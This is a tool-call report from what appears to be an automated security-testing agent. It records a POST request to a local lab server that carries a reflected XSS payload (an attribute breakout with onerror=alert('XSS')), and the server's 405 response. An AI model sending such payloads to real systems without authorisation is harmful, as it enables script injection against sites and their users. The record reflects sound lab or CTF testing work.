# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: post_page_xss_payload
- **Call ID**: 3KlVZbkX29oI5YZ92bF2s8Y8tYz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=x" onerror=alert&#40;'XSS'&#41; x="
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32833/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32833/page)
[info] request packet (295 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32833
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 51

name=x%22+onerror%3Dalert&#40;'XSS'=&%2341%3B+x=%22
[info] remote 127.0.0.1:32833 is open
[info] dns: 198ns, connect: 335.124µs, server: 2.884762ms, total: 3.597925ms
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] request packet [size:295] saved to /home/djx/yakit-projects/temp/http-request-2264895761.txt
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1135772597.txt
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:29:57 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

``````````

## STDERR

(empty)
